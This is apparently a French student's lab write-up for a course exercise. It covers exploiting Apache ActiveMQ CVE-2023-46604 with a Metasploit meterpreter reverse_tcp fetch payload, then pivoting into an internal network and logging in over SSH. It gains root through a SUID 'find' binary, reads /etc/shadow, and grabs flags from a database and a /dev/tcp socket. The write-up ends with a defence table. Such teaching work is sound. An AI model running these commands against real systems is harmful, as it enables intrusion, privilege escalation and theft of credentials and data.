# TP6 · Exploitation, post-exploitation : entrer, pivoter, monter root

**Question du jour :** jusqu'où un attaquant peut-il aller avec le premier serveur qu'il compromet, et où aurait-on pu l'arrêter ?

**Contexte du labo :** deux réseaux. Le poste d'attaque est dans le réseau exposé avec le service ActiveMQ. Derrière, un réseau interne porte un serveur SSH, un portail, une base de données et un service de flag — injoignables directement, car seul ActiveMQ a un pied dans les deux réseaux.

**Flags obtenus :**
- `FLAG{deep_dive_db_access}` — base de données interne
- `FLAG{lateral_movement_success}` — service de flag interne

---

## Mission 0 · Nommer le service exposé et sa version

**Consigne du prof :** identifier le service qui écoute sur `172.23.0.10` et sa version (port hors du top 1000, donc invisible à un scan par défaut), confirmer via la console d'administration, puis trouver la CVE correspondante dans le catalogue KEV de la CISA et sur la fiche NVD, en notant le score CVSS et l'usage par des ransomwares.

**Ce qui a été fait :**
- Scan ciblé `nmap -sV -p 61616 172.23.0.10` → **Apache ActiveMQ 5.17.3** (OpenWire).
- Confirmation de la version via la console web (`localhost:28161`, `admin`/`admin` → *Manage ActiveMQ broker*).
- Recherche de la CVE : **CVE-2023-46604**, listée au catalogue **KEV** de la CISA comme activement exploitée par des ransomwares (HelloKitty, TellYouThePass), score **CVSS 9.8–10.0 (Critique)** sur la fiche NVD.

📸 GLISSE ICI : mission0-1-version-activemq.png

📸 GLISSE ICI : mission0-2-kev-ransomware.png

📸 GLISSE ICI : mission0-3-cvss-nvd.png

**Résultat :** service + version + CVE + statut KEV identifiés avec certitude.

---

## Mission 1 · Obtenir une session sur le service exposé

**Consigne du prof :** dans `msfconsole`, trouver le module correspondant à la CVE, configurer la cible, choisir la cible Linux avec un payload qui fait télécharger la suite par HTTP, lancer l'exploit et vérifier qui on est.

**Ce qui a été fait :**
- `search 2023-46604` → module `exploit/multi/misc/apache_activemq_rce_cve_2023_46604`.
- Configuration : `RHOSTS 172.23.0.10`, cible `Linux`, payload `cmd/linux/http/x64/meterpreter/reverse_tcp` avec `FETCH_SRVHOST`/`FETCH_SRVPORT` réglés sur l'adresse du conteneur d'attaque (`172.23.0.2`).
- Un premier essai a échoué (conflit de port 8080 entre `SRVPORT` et `FETCH_SRVPORT`), corrigé en changeant `SRVPORT` à 8888.
- `run` → session Meterpreter ouverte.

📸 GLISSE ICI : mission1-1-recherche-module.png

📸 GLISSE ICI : mission1-2-session-root.png

**Résultat :** session Meterpreter ouverte sur `172.23.0.10`, `getuid` → `root`. Le mécanisme : ActiveMQ désérialise un objet fourni par le client et une classe Spring permet de charger un fichier XML distant — c'est cette désérialisation non contrôlée (OpenWire) qui exécute le code de l'attaquant.

---

## Mission 2 · Router vers le réseau interne et le scanner

**Consigne du prof :** vérifier que `172.24.0.5` ne répond pas depuis le conteneur, ajouter une route vers `172.24.0.0/24` via la session compromise, puis scanner `172.24.0.4` à `172.24.0.6` *via cette session* et relever les ports ouverts.

**Ce qui a été fait :**
- `ping -c 2 172.24.0.5` depuis le conteneur → 100 % de perte (réseau interne injoignable en direct).
- `route add 172.24.0.0/24 1` dans Metasploit (la session 1 sert de passerelle).
- Scan via `auxiliary/scanner/portscan/tcp` sur `172.24.0.4-172.24.0.6`, ports `22,80,3306,8080` → **80 ouvert sur .4** (portail), **3306 ouvert sur .5** (base de données), **8080 ouvert sur .6** (service de flag).

📸 GLISSE ICI : mission2-1-pivot-scan.png

**Résultat :** le pivot fonctionne — Metasploit voit ces 3 services via la session, alors que le conteneur d'attaque ne les joint toujours pas directement. La machine ActiveMQ, compromise, sert de tremplin car elle a une patte dans les deux réseaux (dual-homed), sans filtrage entre eux.

---

## Mission 3 · Entrer sur le serveur interne et énumérer les droits

**Consigne du prof :** ouvrir une session SSH vers `172.24.0.3` (atteint via la route de la mission 2) avec le compte fourni (`jump`/`jump3r!`, supposé volé en amont), regarder qui on est, puis chercher les binaires SUID et repérer celui qui n'a rien à faire là.

**Ce qui a été fait :**
- `auxiliary/scanner/ssh/ssh_login` avec `RHOSTS 172.24.0.3`, `jump`/`jump3r!` → session SSH ouverte.
- `id` → `uid=1000(jump)`, utilisateur simple, pas root.
- `find / -perm -4000 2>/dev/null` → liste des binaires SUID. Parmi eux, **`/usr/bin/find`** est l'anomalie : ce n'est jamais un SUID root par défaut sur un système sain.

📸 GLISSE ICI : mission3-1-ssh-suid.png

**Résultat :** shell obtenu en tant que `jump`, binaire SUID anormal identifié (`find`).

---

## Mission 4 · Devenir root avec le SUID, puis lire la base de données

**Consigne du prof :** utiliser `find` pour obtenir un shell privilégié et vérifier l'`euid` avec `id`, relever une ligne de `/etc/shadow` pour prouver la lecture root, revenir à Metasploit (`background`), puis interroger la base de données interne (`root`/`int3rnal`) pour sortir `select * from corpdb.secrets`.

**Ce qui a été fait :**
- `find . -exec /bin/bash -p \; -quit` (la technique GTFOBins pour `find` : il tourne avec l'euid de son propriétaire, root, et transmet ce privilège au shell lancé via `-exec`, à condition d'utiliser `-p` pour ne pas abandonner les privilèges).
- `id` → `euid=0(root)` confirmé.
- `head -1 /etc/shadow` → ligne lue avec succès, preuve de l'accès root.
- `background` puis module `auxiliary/admin/mysql/mysql_sql` sur `172.24.0.5` (`root`/`int3rnal`), requête `select * from corpdb.secrets`.

📸 GLISSE ICI : mission4-1-privesc-shadow.png

📸 GLISSE ICI : mission4-2-flag-db.png

**Résultat :** `euid=0(root)` confirmé + `FLAG{deep_dive_db_access}` obtenu.

---

## Mission 5 · Prendre le flag du service de flag depuis le serveur interne

**Consigne du prof :** depuis le shell root du serveur interne, ouvrir une connexion vers `172.24.0.6:8080` (injoignable depuis le conteneur d'attaque, mais joignable depuis le serveur interne) et lire la réponse — sans client HTTP, via le socket bash `/dev/tcp`.

**Ce qui a été fait :**
- `exec 3<>/dev/tcp/172.24.0.6/8080` → ouverture d'un socket TCP brut directement avec bash.
- `cat <&3` → lecture de la réponse.

📸 GLISSE ICI : mission5-1-flag-lateral.png

**Résultat :** `FLAG{lateral_movement_success}` obtenu.

---

## Mission 6 · Écrire la défense de chaque étape

**Consigne du prof :** pour chacune des quatre marches (service exposé, pivot, SSH faible, SUID), donner une parade et nommer le risque résiduel — pas une liste de bonnes intentions.

| Attaque | Ce qui l'a permise | Parade | Risque résiduel |
|---|---|---|---|
| **RCE ActiveMQ** | Broker 5.17.3 exposé, désérialisation OpenWire non contrôlée | Patch management, ne pas exposer le port 61616 directement sur Internet, WAF en amont | Une future CVE non encore connue (0-day) reste possible sur un service exposé, même patché |
| **Pivot vers l'interne** | Machine compromise avec une patte dans les deux réseaux, aucun filtrage entre eux | Segmentation réseau, deny par défaut entre zones, bastion dédié pour les flux inter-zones | Un service qui doit légitimement communiquer entre les deux zones reste un point de passage possible s'il est compromis |
| **SSH sur le serveur interne** | Mot de passe faible, pas de MFA | Mots de passe forts, MFA, restriction par IP, fail2ban | Le facteur humain reste exploitable (phishing, réutilisation de mots de passe, vol de session) |
| **Escalade root (SUID find)** | Bit SUID actif sur un binaire qui n'en a pas besoin | Principe du moindre privilège, audit régulier des SUID, `no_new_privs` quand c'est possible | Un audit n'est jamais parfait : une mise à jour ou une mauvaise installation peut réintroduire la faille |

**Conclusion :** un seul service mal sécurisé en façade (RCE ActiveMQ), combiné à une absence de segmentation réseau, a suffi pour atteindre tout le réseau interne. C'est l'absence de segmentation (étape 2) qui a transformé une faille isolée en compromission totale.

---

## Rappel — remise Moodle

> Remettez, pour **une seule mission**, une capture du moment clé, le résultat obtenu, et une phrase qui explique le mécanisme et sa défense. On veut une explication, pas un flag brut.

Exemple de phrase courte réutilisable (Mission 4, escalade de privilèges) :

> *Le binaire `find` possédait le bit SUID alors qu'il n'en a pas besoin : lancé avec `-exec /bin/bash -p`, il transmet au shell l'euid de son propriétaire (root). La parade est un audit régulier des SUID et l'application du principe du moindre privilège.*